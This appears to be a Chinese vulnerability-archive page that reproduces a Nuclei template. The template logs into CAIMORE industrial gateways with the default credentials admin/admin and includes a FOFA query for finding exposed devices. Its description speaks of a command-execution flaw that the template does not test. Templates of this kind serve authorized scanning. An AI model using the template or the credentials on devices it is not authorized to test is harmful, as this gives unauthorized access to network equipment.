---
title: 'caimore-default-login: CAIMORE Gateway Default Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CAIMORE Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/caimore/caimore-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hrG7yk4PuaFpnp3Z1imdpegbjmyeSO-pkkDCrrxjraATRHkaPgy55TE9_OKgQ0CF-xmB9CSWPvbBNEf_GSjhuzmsI22FNsvIOdEaqTtr
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/caimore/caimore-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://github.com/projectdiscovery/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# caimore-default-login: CAIMORE Gateway Default Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hrG7yk4PuaFpnp3Z1imdpegbjmyeSO-pkkDCrrxjraATRHkaPgy55TE9_OKgQ0CF-xmB9CSWPvbBNEf_GSjhuzmsI22FNsvIOdEaqTtr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CAIMORE Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The gateway of Xiamen Caimao Communication Technology Co., Ltd. is designed with open software architecture. It is a metal shell design, with two Ethernet RJ45 interfaces, and an industrial design wireless gateway using 3G/4G/5G wide area network for Internet communication. There is a command execution vulnerability in the formping file of the gateway of Xiamen Caimao Communication Technology Co., Ltd. An attacker can use this vulnerability to arbitrarily execute code on the server side, write to the back door, obtain server permissions, and then control the entire web server.

## PoC

```yaml
id: caimore-default-login

info:
  name: CAIMORE Gateway  Default Login - Detect
  author: pussycat0x
  severity: high
  description: |
    The gateway of Xiamen Caimao Communication Technology Co., Ltd. is designed with open software architecture. It is a metal shell design, with two Ethernet RJ45 interfaces, and an industrial design wireless gateway using 3G/4G/5G wide area network for Internet communication. There is a command execution vulnerability in the formping file of the gateway of Xiamen Caimao Communication Technology Co., Ltd. An attacker can use this vulnerability to arbitrarily execute code on the server side, write to the back door, obtain server permissions, and then control the entire web server.
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="CAIMORE-Gateway"
  tags: ciamore-gateway,default-login,vuln

http:
  - raw:
      - |
        GET /index.asp HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "AR9344_GATEWAY"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cdee6efe12c1b8bd2155952998af171504c551719034318e167398650ad8dedd02207e21ef896816abd5ec55994e4c840b512f27609c35c0d7186f0f39a604d9ddf6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_caimore-default-login-caimore-gateway-default-login-detect.yaml`](../../pocs/2025/2025_caimore-default-login-caimore-gateway-default-login-detect.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/caimore/caimore-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://github.com/projectdiscovery/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
